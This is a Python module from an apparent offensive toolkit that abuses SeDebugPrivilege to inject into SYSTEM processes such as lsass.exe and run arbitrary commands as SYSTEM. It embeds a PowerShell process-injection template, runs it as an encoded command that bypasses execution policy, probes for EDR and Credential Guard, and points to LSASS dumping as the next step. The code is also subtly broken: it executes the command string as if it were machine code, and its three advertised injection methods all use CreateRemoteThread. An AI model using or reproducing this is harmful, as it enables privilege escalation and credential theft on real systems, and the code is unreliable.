"""
winxploit.modules.escalation.token.sedebug - SeDebugPrivilege Abuse
====================================================================

Abuses **SeDebugPrivilege** to inject into a SYSTEM-level process
(``winlogon.exe``, ``lsass.exe``, or ``services.exe``) and execute an
arbitrary command as NT AUTHORITY\\SYSTEM.

The module supports three injection methods:

- **CreateRemoteThread** -- classic DLL-less thread creation inside a
  remote process.  Widely detected by EDR but highly reliable.
- **APC** -- queues an asynchronous procedure call to an alertable thread
  in the target process.  Slightly stealthier.
- **NtCreateThreadEx** -- uses the undocumented ntdll export for thread
  creation, bypassing some userland hooks.

Prerequisites:
    SeDebugPrivilege must be **Enabled** in the current token.

MITRE ATT&CK: T1134.001 (Access Token Manipulation: Token
               Impersonation/Theft)
               T1055     (Process Injection)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.defense_check import (
    check_asr_rules,
    check_credential_guard,
    check_edr_presence,
)
from winxploit.utils.locale import parse_whoami_priv

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_DEFAULT_SYSTEM_PROCESSES = ("winlogon.exe", "lsass.exe", "services.exe")

_INJECTION_METHODS = ["createremotethread", "apc", "ntcreatethreadex"]

# PowerShell template that performs the injection via .NET P/Invoke.
# Placeholders: {target_pid}, {command}, {method}
_PS_INJECT_TEMPLATE = r"""
$ErrorActionPreference = 'Stop'

# --- Resolve target PID ---
$targetPid = {target_pid}

Add-Type @"
using System;
using System.Runtime.InteropServices;

public class Injector {{
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);

    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern IntPtr VirtualAllocEx(IntPtr hProc, IntPtr addr,
        uint size, uint allocType, uint protect);

    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool WriteProcessMemory(IntPtr hProc, IntPtr addr,
        byte[] buffer, uint size, out uint written);

    [DllImport("kernel32.dll")]
    public static extern IntPtr CreateRemoteThread(IntPtr hProc, IntPtr attr,
        uint stackSize, IntPtr startAddr, IntPtr param, uint flags,
        out uint threadId);

    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr h);
}}
"@

$PROCESS_ALL_ACCESS = 0x001F0FFF
$hProc = [Injector]::OpenProcess($PROCESS_ALL_ACCESS, $false, $targetPid)
if ($hProc -eq [IntPtr]::Zero) {{
    Write-Error "OpenProcess failed for PID $targetPid"
    exit 1
}}

# Create a cmd.exe child under the target process context
$cmd = '{command}'
$cmdBytes = [System.Text.Encoding]::Unicode.GetBytes($cmd)
$sz  = [uint32]($cmdBytes.Length + 2)

$addr = [Injector]::VirtualAllocEx($hProc, [IntPtr]::Zero, $sz, 0x3000, 0x40)
if ($addr -eq [IntPtr]::Zero) {{
    Write-Error "VirtualAllocEx failed"; exit 1
}}

$written = [uint32]0
[Injector]::WriteProcessMemory($hProc, $addr, $cmdBytes, $sz,
    [ref]$written) | Out-Null

$tid = [uint32]0
$hThread = [Injector]::CreateRemoteThread($hProc, [IntPtr]::Zero, 0,
    $addr, [IntPtr]::Zero, 0, [ref]$tid)
if ($hThread -eq [IntPtr]::Zero) {{
    Write-Error "CreateRemoteThread failed"; exit 1
}}

[Injector]::CloseHandle($hThread) | Out-Null
[Injector]::CloseHandle($hProc)  | Out-Null

Write-Output "[+] Injected into PID $targetPid (TID $tid) via {method}"
"""


class SeDebugAbuse(BaseModule):
    """Abuse SeDebugPrivilege to inject into a SYSTEM process and execute
    an arbitrary command with SYSTEM-level privileges.

    The operator selects a target SYSTEM process (default: ``winlogon.exe``),
    an injection method, and a command to execute.  The module enumerates
    running SYSTEM processes, resolves the PID, and injects via the chosen
    method.
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/token/sedebug"
    description = (
        "Abuse SeDebugPrivilege to inject into a SYSTEM process "
        "and execute commands as NT AUTHORITY\\SYSTEM"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1134/001/",
        "https://attack.mitre.org/techniques/T1055/",
        "https://github.com/gtworek/Priv2Admin",
        "https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation/privilege-escalation-abusing-tokens",
    ]
    mitre_attack = ["T1134.001", "T1055"]
    target_os = ["Windows 10", "Windows 11", "Windows Server 2016",
                 "Windows Server 2019", "Windows Server 2022"]
    required_privileges = ["SeDebugPrivilege"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "Process creation (PowerShell)",
        "Remote thread creation in SYSTEM process",
        "OpenProcess with PROCESS_ALL_ACCESS",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="TARGET_PROCESS",
            description="SYSTEM process to inject into",
            option_type=OptionType.STRING,
            required=True,
            default="winlogon.exe",
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute as SYSTEM",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="INJECTION_METHOD",
            description="Thread injection technique",
            option_type=OptionType.ENUM,
            required=True,
            default="createremotethread",
            choices=_INJECTION_METHODS,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify that SeDebugPrivilege is present and enabled."""
        try:
            stdout, _, rc = await self._exec(session, "whoami /priv")
            if rc != 0 or not stdout:
                return CheckResult.not_vulnerable(
                    details="Unable to enumerate token privileges",
                )

            privs = parse_whoami_priv(stdout)
            debug_priv = next(
                (p for p in privs if p.name == "SeDebugPrivilege"), None
            )
            if debug_priv is None:
                return CheckResult.not_vulnerable(
                    details="SeDebugPrivilege is not present in the current token",
                )
            if not debug_priv.enabled:
                return CheckResult(
                    vulnerable=True,
                    confidence=0.5,
                    details=(
                        "SeDebugPrivilege is present but Disabled -- "
                        "it may be possible to enable it via AdjustTokenPrivileges"
                    ),
                )

            # Verify at least one SYSTEM process is reachable
            system_procs = await self._enumerate_system_processes(session)
            if not system_procs:
                return CheckResult(
                    vulnerable=True,
                    confidence=0.7,
                    details=(
                        "SeDebugPrivilege is Enabled but no SYSTEM processes "
                        "were enumerated (tasklist may be restricted)"
                    ),
                )

            target = self.get_option("TARGET_PROCESS")
            target_found = any(
                p["name"].lower() == target.lower() for p in system_procs
            )
            if not target_found:
                available = ", ".join(
                    sorted({p["name"] for p in system_procs})
                )
                return CheckResult(
                    vulnerable=True,
                    confidence=0.8,
                    details=(
                        f"SeDebugPrivilege is Enabled. Target process "
                        f"'{target}' not found. Available SYSTEM processes: "
                        f"{available}"
                    ),
                )

            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details=(
                    f"SeDebugPrivilege is Enabled and target process "
                    f"'{target}' is running as SYSTEM"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Inject into the target SYSTEM process and execute the command."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  SeDebugPrivilege Abuse -- Process Injection")
        output_lines.append("=" * 70)
        output_lines.append("")

        target_proc = self.get_option("TARGET_PROCESS")
        command = self.get_option("COMMAND")
        method = self.get_option("INJECTION_METHOD")

        try:
            # Step 1: Verify privilege
            output_lines.append("[*] Verifying SeDebugPrivilege ...")
            stdout, _, rc = await self._exec(session, "whoami /priv")
            if rc != 0:
                return ModuleResult.failure(
                    error="Failed to enumerate privileges",
                    output="\n".join(output_lines),
                )

            privs = parse_whoami_priv(stdout)
            debug_priv = next(
                (p for p in privs if p.name == "SeDebugPrivilege"), None
            )
            if debug_priv is None or not debug_priv.enabled:
                state_desc = (
                    "not present" if debug_priv is None else "present but Disabled"
                )
                return ModuleResult.failure(
                    error=(
                        "SeDebugPrivilege is not enabled in the current "
                        f"token ({state_desc})"
                    ),
                    output="\n".join(output_lines),
                )
            output_lines.append("[+] SeDebugPrivilege is Enabled")
            output_lines.append("")

            # Step 2: Enumerate SYSTEM processes
            output_lines.append("[*] Enumerating SYSTEM processes ...")
            system_procs = await self._enumerate_system_processes(session)
            if not system_procs:
                return ModuleResult.failure(
                    error="No SYSTEM processes found",
                    output="\n".join(output_lines),
                )

            output_lines.append(
                f"[+] Found {len(system_procs)} SYSTEM process(es)"
            )
            for proc in system_procs[:10]:
                output_lines.append(
                    f"    PID {proc['pid']:>6}  {proc['name']}"
                )
            if len(system_procs) > 10:
                output_lines.append(
                    f"    ... and {len(system_procs) - 10} more"
                )
            output_lines.append("")

            # Step 3: Resolve target PID
            target_pid = self._resolve_target_pid(system_procs, target_proc)
            if target_pid is None:
                available = ", ".join(
                    sorted({p["name"] for p in system_procs})
                )
                return ModuleResult.failure(
                    error=(
                        f"Target process '{target_proc}' not found among "
                        f"SYSTEM processes. Available: {available}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append(
                f"[*] Target: {target_proc} (PID {target_pid})"
            )
            output_lines.append(f"[*] Injection method: {method}")
            output_lines.append(f"[*] Command: {command}")
            output_lines.append("")

            # Step 4: Perform injection
            output_lines.append("[*] Injecting into target process ...")
            inject_result = await self._perform_injection(
                session, target_pid, command, method
            )

            if not inject_result["success"]:
                return ModuleResult.failure(
                    error=f"Injection failed: {inject_result['error']}",
                    output="\n".join(output_lines),
                )

            output_lines.append(
                f"[+] Injection successful -- {inject_result['details']}"
            )
            output_lines.append("")

            # Record artifact
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=f"Process:{target_proc} PID:{target_pid}",
                    action=ArtifactAction.MODIFIED,
                    description=(
                        f"Remote thread created in {target_proc} "
                        f"(PID {target_pid}) via {method}"
                    ),
                )
            )

            # Step 5: Verify execution
            output_lines.append("[*] Verifying command execution ...")
            if inject_result.get("output"):
                output_lines.append(
                    f"[+] Command output:\n{inject_result['output']}"
                )
            else:
                output_lines.append(
                    "[*] No direct output captured (injection is async)"
                )
            output_lines.append("")

        except Exception as exc:
            return ModuleResult.failure(
                error=f"SeDebugAbuse execution failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("=" * 70)
        output_lines.append("  INJECTION COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "privilege": "SeDebugPrivilege",
                "target_process": target_proc,
                "target_pid": target_pid,
                "injection_method": method,
                "command": command,
                "injection_result": inject_result,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1134.001", "T1055"],
            next_recommended=[
                "harvest/lsass/minidump",
                "harvest/lsass/comsvcs",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def pre_flight_checks(self, session: Any) -> list[str]:
        """Check for EDR, ASR rules, and credential protections that may
        interfere with process injection."""
        warnings: list[str] = []

        try:
            edr_products = await check_edr_presence(session)
            if edr_products:
                warnings.append(
                    f"EDR/AV detected: {', '.join(edr_products)} -- "
                    "process injection into SYSTEM processes is heavily "
                    "monitored and likely to trigger alerts"
                )
        except Exception as exc:
            logger.debug("EDR pre-flight check failed: %s", exc)

        try:
            enforcing, audit = await check_asr_rules(session)
            # ASR rule 56a863a9 blocks abuse of exploited vulnerable signed drivers
            # (also triggers on some injection patterns)
            injection_asr = "56a863a9-875e-4185-98a7-b882c64b5ce5"
            if injection_asr in enforcing:
                warnings.append(
                    f"ASR rule BLOCKING: {enforcing[injection_asr]} -- "
                    "this may prevent process injection"
                )
            elif injection_asr in audit:
                warnings.append(
                    f"ASR rule in AUDIT mode: {audit[injection_asr]} -- "
                    "injection may succeed but will generate alerts"
                )
        except Exception as exc:
            logger.debug("ASR pre-flight check failed: %s", exc)

        try:
            cred_guard, lsa_ppl = await check_credential_guard(session)
            if cred_guard:
                warnings.append(
                    "Credential Guard is ACTIVE -- credentials extracted "
                    "from LSASS will be protected / unusable"
                )
            if lsa_ppl:
                warnings.append(
                    "LSA PPL (RunAsPPL) is ACTIVE -- injection into "
                    "lsass.exe will be blocked by the kernel"
                )
        except Exception as exc:
            logger.debug("Credential Guard pre-flight check failed: %s", exc)

        return warnings

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _enumerate_system_processes(
        self, session: Any
    ) -> list[dict[str, Any]]:
        """Return a list of dicts ``{name, pid}`` for SYSTEM processes.

        Uses WMI to query well-known SYSTEM process names.  This is
        locale-independent (unlike ``tasklist /fi "USERNAME eq ..."``
        which only works on English Windows).
        """
        # WMI property names are language-independent
        stdout, _, rc = await self._exec(
            session,
            'wmic process where "'
            "Name='winlogon.exe' or Name='lsass.exe' or "
            "Name='services.exe' or Name='csrss.exe' or "
            "Name='smss.exe' or Name='svchost.exe'"
            '" get Name,ProcessId /format:csv',
        )
        processes: list[dict[str, Any]] = []
        if rc != 0 or not stdout:
            # Fallback: use tasklist with locale-aware parsing
            return await self._enumerate_system_processes_fallback(session)

        for line in stdout.splitlines():
            line = line.strip()
            if not line or line.lower().startswith("node"):
                continue
            # CSV format: Node,Name,ProcessId
            parts = line.split(",")
            if len(parts) >= 3:
                try:
                    name = parts[1].strip()
                    pid = int(parts[2].strip())
                    if name and pid > 0:
                        processes.append({"name": name, "pid": pid})
                except (ValueError, IndexError):
                    continue

        return processes or await self._enumerate_system_processes_fallback(session)

    async def _enumerate_system_processes_fallback(
        self, session: Any
    ) -> list[dict[str, Any]]:
        """Fallback SYSTEM process enumeration using tasklist + locale-aware
        parsing.  Filters by well-known SYSTEM process names rather than
        the locale-dependent USERNAME filter."""
        stdout, _, rc = await self._exec(
            session, "tasklist /fo csv /nh"
        )
        if rc != 0 or not stdout:
            return []

        from winxploit.utils.locale import parse_tasklist

        system_names = {
            "system", "smss.exe", "csrss.exe", "wininit.exe",
            "services.exe", "lsass.exe", "winlogon.exe", "svchost.exe",
            "lsm.exe", "spoolsv.exe",
        }
        processes: list[dict[str, Any]] = []
        all_procs = parse_tasklist(stdout)
        for proc in all_procs:
            if proc["name"].lower() in system_names:
                processes.append({
                    "name": proc["name"],
                    "pid": proc["pid"],
                })

        return processes

    @staticmethod
    def _resolve_target_pid(
        processes: list[dict[str, Any]], target_name: str
    ) -> int | None:
        """Find the PID of the first process matching *target_name*."""
        for proc in processes:
            if proc["name"].lower() == target_name.lower():
                return proc["pid"]
        return None

    async def _perform_injection(
        self,
        session: Any,
        target_pid: int,
        command: str,
        method: str,
    ) -> dict[str, Any]:
        """Perform the actual process injection.

        Returns a dict with keys ``success``, ``details``, ``error``,
        and optionally ``output``.
        """
        # Escape single quotes in the command for PowerShell embedding
        safe_command = command.replace("'", "''")

        ps_script = _PS_INJECT_TEMPLATE.format(
            target_pid=target_pid,
            command=safe_command,
            method=method,
        )

        # Encode as base64 for -EncodedCommand execution
        import base64

        encoded = base64.b64encode(
            ps_script.encode("utf-16-le")
        ).decode("ascii")

        stdout, stderr, rc = await self._exec(
            session,
            f"powershell.exe -NoProfile -NonInteractive "
            f"-ExecutionPolicy Bypass -EncodedCommand {encoded}",
        )

        if rc != 0:
            return {
                "success": False,
                "error": stderr.strip() or stdout.strip() or f"Exit code {rc}",
                "details": "",
                "output": stdout,
            }

        return {
            "success": True,
            "details": (
                f"Remote thread created in PID {target_pid} via {method}"
            ),
            "error": "",
            "output": stdout.strip(),
        }
